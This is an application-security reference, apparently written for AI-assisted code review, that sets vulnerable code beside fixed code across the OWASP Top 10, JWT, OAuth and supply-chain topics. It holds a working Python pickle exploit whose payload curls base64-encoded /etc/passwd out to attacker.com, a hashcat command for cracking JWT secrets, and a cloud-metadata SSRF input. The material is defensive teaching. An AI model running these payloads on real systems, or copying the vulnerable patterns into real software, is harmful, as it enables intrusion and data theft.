# Application Security Reference
## OWASP Top 10 | API Security Top 10 | Auth | JWT | OAuth | Supply Chain

> **Load this when:** Reviewing web application code, API endpoints, authentication systems, or supply chain dependencies.

---

## 1. OWASP Top 10 2021 — Code-Level Patterns

### A01 — Broken Access Control (Most Common, 94% of Apps)

**BOLA (Broken Object Level Authorization) — The #1 API vulnerability:**
```javascript
// ❌ VULNERABLE: Any authenticated user reads any user's data
app.get('/api/users/:userId/orders', authenticateToken, async (req, res) => {
  const orders = await db.query('SELECT * FROM orders WHERE user_id = $1', [req.params.userId]);
  res.json(orders.rows); // Attacker changes :userId to victim's ID
});

// ✅ FIXED: Derive user ONLY from authenticated session
app.get('/api/my/orders', authenticateToken, async (req, res) => {
  const orders = await db.query('SELECT * FROM orders WHERE user_id = $1', [req.user.id]);
  res.json(orders.rows); // No injectable object ID in URL
});
```

**BFLA (Broken Function Level Authorization) — Admin endpoint exposure:**
```javascript
function authorizeRole(...allowedRoles) {
  return (req, res, next) => {
    if (!req.user || !allowedRoles.includes(req.user.role)) {
      console.warn(`BFLA attempt: User ${req.user?.id} (role: ${req.user?.role}) accessed ${req.path}`);
      return res.status(403).json({ error: 'Forbidden: Insufficient privileges' });
    }
    next();
  };
}

// Apply to ALL HTTP methods on sensitive routes
app.route('/api/users/:userId/role')
  .all(authenticateToken, authorizeRole('admin'))
  .get(getRole)
  .put(updateRole)
  .delete(deleteUser);
```

### A02 — Cryptographic Failures (Secrets & Data Exposure)

**The #1 pattern in vibe-coded apps — NEXT_PUBLIC_ exposure:**
```bash
# DANGEROUS: These are inlined into the JavaScript bundle at build time
NEXT_PUBLIC_DATABASE_URL=postgres://...    # Exposed in browser DevTools
NEXT_PUBLIC_OPENAI_KEY=sk-...             # Anyone can steal your API credits
NEXT_PUBLIC_STRIPE_SECRET=sk_live_...     # Financial catastrophe

# SAFE: Server-only variables (no NEXT_PUBLIC_ prefix)
DATABASE_URL=postgres://...               # Only accessible server-side
OPENAI_API_KEY=sk-...                    # Never sent to client
STRIPE_SECRET_KEY=sk_live_...            # Protected in server routes
```

**Vercel blocked 17,000+ deployments in 30 days for NEXT_PUBLIC_ secret exposure.**
**1,000+ developers nearly leaked Supabase backend keys via this prefix.**

### A03 — Injection (SQL, NoSQL, Command, LDAP)

**Parameterized query patterns — all major ORMs:**
```typescript
// ❌ VULNERABLE — SQL injection via template literal
const query = `SELECT * FROM users WHERE email = '${email}'`;

// ✅ SAFE — Raw pg parameterized (positional parameters)
const result = await pool.query('SELECT * FROM users WHERE email = $1', [email]);

// ✅ SAFE — Prisma (fully auto-parameterized, type-safe)
const user = await prisma.user.findUnique({ where: { email } });

// ✅ SAFE — Drizzle ORM
const users = await db.select().from(usersTable).where(eq(usersTable.email, email));

// ⚠️ DANGEROUS — Prisma escape hatch, bypasses ALL protection
await prisma.$queryRawUnsafe(`SELECT * FROM users WHERE name = '${input}'`); // NEVER USE
```

**Input validation with Zod (full schema):**
```typescript
import { z } from 'zod';

export const RegisterUserSchema = z.object({
  name:     z.string().min(1).max(100).trim(),
  email:    z.string().email().transform(e => e.toLowerCase().trim()),
  password: z.string().min(8).max(128)
              .regex(/[A-Z]/, 'Must contain uppercase')
              .regex(/[0-9]/, 'Must contain number')
              .regex(/[^A-Za-z0-9]/, 'Must contain special character'),
  bio:      z.string().max(500).transform(val => val.replace(/<[^>]*>/g, '')).optional(),
  role:     z.enum(['user', 'admin', 'editor']).default('user'),
});

// Express middleware factory
function validate<T extends z.ZodSchema>(schema: T) {
  return (req, res, next) => {
    const result = schema.safeParse(req.body);
    if (!result.success)
      return res.status(400).json({ error: 'Validation failed', details: result.error.issues });
    req.body = result.data; // Replace with sanitized/coerced data
    next();
  };
}
```

**Python pickle deserialization RCE:**
```python
# ❌ DANGEROUS: pickle.loads() executes arbitrary code — do not use on untrusted data
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ("curl attacker.com/exfil?d=$(cat /etc/passwd | base64)",))
pickle.loads(pickle.dumps(Exploit()))  # Full RCE

# ✅ SAFE: Use JSON or msgpack — cannot execute code
import json
data = json.loads(serialized)  # Cannot execute, only deserializes primitives
```

### A04 — Insecure Design (Rate Limiting, CSRF)

**Rate limiting with Upstash Redis (serverless-safe):**
```typescript
import { Ratelimit } from '@upstash/ratelimit';
import { Redis } from '@upstash/redis';

const ratelimit = new Ratelimit({
  redis: Redis.fromEnv(),
  limiter: Ratelimit.slidingWindow(10, '10 s'),
  analytics: true,
});

export async function POST(request: NextRequest) {
  const ip = request.ip ?? request.headers.get('x-forwarded-for') ?? '127.0.0.1';
  const { success, limit, remaining, reset } = await ratelimit.limit(`auth:${ip}`);
  
  if (!success) {
    return NextResponse.json(
      { error: 'Too many requests' },
      { status: 429, headers: { 'Retry-After': String(Math.ceil((reset - Date.now()) / 1000)) } }
    );
  }
  // ... proceed with auth
}
```

**Note:** AI tools implement CSRF protection in 0% of generated apps (Tenzai 2025).
Use framework-native CSRF (Next.js server actions use CSRF by default, Express needs `csurf`).

### A05 — Security Misconfiguration (Headers, CORS)

**Security headers — complete Next.js config (AI NEVER generates this):**
```javascript
// next.config.js
const nextConfig = {
  async headers() {
    return [{
      source: '/(.*)',
      headers: [
        { key: 'Content-Security-Policy',
          value: "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; font-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'; upgrade-insecure-requests;" },
        { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains; preload' },
        { key: 'X-Frame-Options', value: 'DENY' },
        { key: 'X-Content-Type-Options', value: 'nosniff' },
        { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
        { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=(), browsing-topics=()' },
      ],
    }];
  },
};
module.exports = nextConfig;
```

**CSP with nonce for Next.js (Google Fonts + Analytics + Supabase):**
```typescript
// middleware.ts
export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');
  const cspHeader = `
    default-src 'self';
    script-src 'self' 'nonce-${nonce}' 'strict-dynamic' https://www.googletagmanager.com;
    style-src 'self' 'nonce-${nonce}' https://fonts.googleapis.com;
    img-src 'self' blob: data: https://www.google-analytics.com;
    font-src 'self' https://fonts.gstatic.com;
    connect-src 'self' https://*.supabase.co https://vitals.vercel-insights.com;
    frame-ancestors 'none'; object-src 'none'; upgrade-insecure-requests;
  `.replace(/\s{2,}/g, ' ').trim();
  
  const response = NextResponse.next({ request: { headers: new Headers(request.headers) } });
  response.headers.set('Content-Security-Policy', cspHeader);
  response.headers.set('x-nonce', nonce);
  return response;
}
```

**Deploy with `Content-Security-Policy-Report-Only` first → monitor violations → switch to enforcing.**

**CORS — AI-generated default is credential theft:**
```javascript
// ❌ AI-generated DANGEROUS CORS
app.use(cors({ origin: '*', credentials: true }));
// Allows any site to make credentialed requests and read responses

// ✅ CORRECT CORS
app.use(cors({
  origin: (origin, callback) => {
    const allowlist = ['https://yourapp.com', 'https://www.yourapp.com'];
    if (!origin || allowlist.includes(origin)) callback(null, true);
    else callback(new Error('Not allowed by CORS'));
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
}));
```

### A06 — Vulnerable & Outdated Components

```bash
# Audit npm dependencies
npm audit --audit-level=high

# Socket.dev — detects malicious packages, not just CVEs
npx socket scan .

# GuardDog — heuristic malicious package detector
pip install guarddog && guarddog pypi scan suspicious-package

# Snyk (free tier)
npx snyk test

# OSV-Scanner (Google, free, comprehensive)
osv-scanner --lockfile package-lock.json
```

### A07 — Authentication Failures

See **JWT Security** and **OAuth 2.0** sections below.

### A08 — Software & Data Integrity Failures

See **Supply Chain** section below.

### A09 — Security Logging & Monitoring Failures

**Minimum required security event logging:**
```typescript
// Required events — log all of these
const SECURITY_EVENTS = {
  AUTH_SUCCESS:    { level: 'info',    retain: '90d' },
  AUTH_FAILURE:    { level: 'warning', retain: '90d' },
  AUTHZ_FAILURE:   { level: 'warning', retain: '90d' },  // BOLA/BFLA attempts
  ADMIN_ACTION:    { level: 'info',    retain: '365d' },
  PASSWORD_CHANGE: { level: 'info',    retain: '365d' },
  SUSPICIOUS_INPUT:{ level: 'warning', retain: '90d' },
  RATE_LIMIT_HIT:  { level: 'warning', retain: '30d' },
};

// Structured log format (machine-parseable)
function securityLog(event: string, req: Request, extra: object = {}) {
  console.warn(JSON.stringify({
    timestamp: new Date().toISOString(),
    event,
    ip: req.ip,
    userId: req.user?.id,
    path: req.path,
    userAgent: req.headers['user-agent'],
    ...extra,
  }));
}
```

### A10 — SSRF (Server-Side Request Forgery)

**5/5 AI coding tools introduced SSRF vulnerabilities (Tenzai benchmark 2025):**
```javascript
// ❌ VULNERABLE: Fetches any URL the user provides
app.get('/proxy', async (req, res) => {
  const { url } = req.query;
  const response = await fetch(url); // Attacker sends: http://169.254.169.254/latest/meta-data/
  res.send(await response.text());
});

// ✅ FIXED: Allowlist-based URL validation
const ALLOWED_HOSTS = ['api.example.com', 'cdn.example.com'];

function validateUrl(urlString: string): URL {
  const url = new URL(urlString);
  if (!ALLOWED_HOSTS.includes(url.hostname)) {
    throw new Error(`Host not allowed: ${url.hostname}`);
  }
  if (!['https:'].includes(url.protocol)) {
    throw new Error(`Protocol not allowed: ${url.protocol}`);
  }
  // Block internal networks
  if (/^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|127\.|169\.254\.)/.test(url.hostname)) {
    throw new Error('Internal network access blocked');
  }
  return url;
}
```

---

## 2. OWASP API Security Top 10 (2023)

| Code | Name | Key Attack | ATT&CK |
|------|------|-----------|--------|
| API1 | Broken Object Level Authorization (BOLA) | Change object ID in URL | T1078 |
| API2 | Broken Authentication | Weak tokens, no expiry | T1078 |
| API3 | Broken Object Property Level Authorization | Mass assignment, over-exposure | T1078 |
| API4 | Unrestricted Resource Consumption | No rate limits → DoS/DoW | T1499 |
| API5 | Broken Function Level Authorization (BFLA) | Access admin endpoints | T1548 |
| API6 | Unrestricted Access to Sensitive Business Flows | Automated cart stuffing, scraping | T1078 |
| API7 | Server Side Request Forgery | Fetch internal metadata | T1090 |
| API8 | Security Misconfiguration | Verbose errors, debug mode on | T1592 |
| API9 | Improper Inventory Management | Shadow/zombie APIs | T1190 |
| API10 | Unsafe Consumption of APIs | Trust 3rd-party data without validation | T1195 |

**Mass Assignment (API3) — remove properties before saving:**
```javascript
// ❌ VULNERABLE: Attacker adds {"role": "admin", "isVerified": true} to body
app.put('/api/users/:id', async (req, res) => {
  await db.update('users', req.body, { id: req.params.id }); // Saves everything

// ✅ FIXED: Explicit allow-list of updatable fields
app.put('/api/users/:id', async (req, res) => {
  const allowedFields = ['name', 'bio', 'avatar'];
  const safeUpdate = Object.fromEntries(
    Object.entries(req.body).filter(([k]) => allowedFields.includes(k))
  );
  await db.update('users', safeUpdate, { id: req.user.id });
```

---

## 3. JWT Security

**42% of AI-generated JWT code uses hardcoded secrets (Cloud Security Alliance 2025).**

**Algorithm confusion attack (RS256 → HS256) — still exploited in 2026:**
```javascript
// ❌ VULNERABLE: Reads 'alg' from the token header — attacker controls this
const decoded = jwt.verify(token, publicKey);

// ✅ FIXED: Explicit algorithm allowlist — rejects 'none', HS256, everything unexpected
const decoded = jwt.verify(token, publicKey, {
  algorithms: ['RS256'],   // Only RS256 accepted
  issuer: 'https://myapp.com',
  audience: 'my-api',
  clockTolerance: 30       // 30 second drift tolerance
});
```

**JWT secret strength — brute force check:**
```bash
# Hashcat cracks weak HS256 secrets in seconds
hashcat -a 0 -m 16500 "$JWT_TOKEN" /usr/share/wordlists/rockyou.txt

# Generate cryptographically strong secret (RFC 7518 requires ≥256 bits for HS256)
node -e "console.log(require('crypto').randomBytes(64).toString('hex'))"
```

**JWT storage (XSS vs. CSRF trade-off):**
```
localStorage    → XSS-extractable (any script on page can steal token)
sessionStorage  → XSS-extractable (same as localStorage)  
httpOnly cookie → XSS-immune, but CSRF risk (mitigate with SameSite=Strict + CSRF token)
in-memory       → XSS-immune, lost on page refresh (good for access tokens)

BEST PRACTICE: 
  - Short-lived access token in memory (15 min)
  - Long-lived refresh token in httpOnly, Secure, SameSite=Strict cookie
```

**JWT validation checklist:**
```
□ Algorithm explicitly specified (not from token header)
□ Secret length ≥32 bytes for HS256, RSA 2048+ for RS256
□ exp (expiration) validated — access tokens: 15min, refresh: 7d max
□ iss (issuer) validated
□ aud (audience) validated  
□ nbf (not before) validated if present
□ Token stored in httpOnly cookie, not localStorage
□ Refresh token rotation implemented
□ Token revocation list for logout
```

---

## 4. OAuth 2.0 & PKCE

**Implicit flow is removed in OAuth 2.1.** It exposes tokens in URL fragments (browser history, referrer headers, server logs). Use Authorization Code + PKCE.

```typescript
// PKCE — binds authorization request to token exchange
function generatePKCE() {
  const codeVerifier = crypto.randomBytes(32).toString('base64url');
  const codeChallenge = crypto.createHash('sha256').update(codeVerifier).digest('base64url');
  return { codeVerifier, codeChallenge };
}

// Step 1: Authorization request (include challenge)
const { codeVerifier, codeChallenge } = generatePKCE();
sessionStorage.setItem('pkce_verifier', codeVerifier);
authUrl.searchParams.set('code_challenge', codeChallenge);
authUrl.searchParams.set('code_challenge_method', 'S256');

// Step 2: Token exchange (include verifier — proves identity)
const tokenResponse = await fetch('/oauth/token', {
  method: 'POST',
  body: new URLSearchParams({
    grant_type: 'authorization_code',
    code: authorizationCode,
    code_verifier: sessionStorage.getItem('pkce_verifier'), // Proof of identity
    redirect_uri: 'https://yourapp.com/callback',
  }),
});
```

---

## 5. Supply Chain Security

### The Slopsquatting Threat (2025 Data)
- ~20% of AI code suggestions recommend non-existent packages (USENIX Security 2025)
- 43% of hallucinated package names repeat consistently — weaponizable
- `huggingface-cli` (PyPI proof-of-concept): 30,000+ downloads in 3 months
- Aikido identified 128 phantom packages totaling 121,539 downloads (Jul 2025 – Jan 2026)
- **Rule: Always verify every AI-suggested package against the actual registry before `npm install`**

### Dependency Confusion Defense
```ini
# .npmrc — pin scoped packages to private registry
@company:registry=https://private-registry.company.com/
//private-registry.company.com/:_authToken=${AUTH_TOKEN}
always-auth=true
```

### SLSA Framework (v1.2 Build Track)
| Level | What It Provides |
|-------|-----------------|
| Build L1 | Automated build + provenance generation (who/where/when) |
| Build L2 | Hosted build + signed provenance (tamper-resistant) |
| Build L3 | Isolated ephemeral builds + non-falsifiable provenance (insider protection) |

### Sigstore Keyless Signing
```bash
# Sign a container image (keyless — OIDC browser auth)
cosign sign $IMAGE_URI_DIGEST

# Verify a signed image
cosign verify $IMAGE \
  --certificate-identity=deployer@yourorg.com \
  --certificate-oidc-issuer=https://accounts.google.com

# Publish npm with SLSA provenance (GitHub Actions)
npm publish --provenance --access public
```

### Package Security Scanning
```bash
# Secrets in git history (pre-commit + CI)
gitleaks git -v .
trufflehog git https://github.com/your-org/repo.git --only-verified

# Pre-commit hook
# .pre-commit-config.yaml:
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.24.2
    hooks:
      - id: gitleaks

# Malicious package detection (beyond CVEs)
npx socket scan .           # Socket.dev — behavioral analysis
pip install guarddog && guarddog pypi scan <package>
```

### Notable Typosquatting Attacks (2024–2026)
| Package | Squatting | Payload |
|---------|-----------|---------|
| `node-hide-console-windows` (extra "s") | `node-hide-console-window` | r77 rootkit via Discord bot |
| `@typescript_eslinter/eslint` | `@typescript-eslint/eslint` | Persistent Windows trojan |
| `jest-fet-mock` | `jest-fetch-mock` | Ethereum C2 |
| `haski` | `husky` (12.6M+ weekly downloads) | Data exfil |
| dYdX (Feb 2026) | Both npm + PyPI | Wallet stealers |
